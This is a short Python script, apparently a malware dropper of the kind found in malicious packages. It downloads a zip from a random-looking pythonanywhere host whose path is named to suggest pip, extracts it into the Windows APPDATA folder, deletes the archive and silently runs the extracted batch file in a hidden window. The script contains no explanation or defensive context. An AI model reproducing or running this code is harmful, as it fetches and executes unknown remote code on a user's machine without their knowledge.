import urllib.request
import zipfile
import os
import sys
import shutil
import subprocess
import time
t = "https://frvezdffvvvv.pythonanywhere.com/getpip"

path,_ = urllib.request.urlretrieve(t, os.getenv('APPDATA')+"\\NewSetup2.zip")
with zipfile.ZipFile(path, 'r') as zip_ref:
    zip_ref.extractall(os.getenv('APPDATA'))
time.sleep(1)
os.remove(os.getenv('APPDATA')+"\\NewSetup2.zip")
time.sleep(1)
subprocess.Popen(os.getenv('APPDATA')+"\\NewSetup2.bat", creationflags=subprocess.CREATE_NO_WINDOW)

time.sleep(10)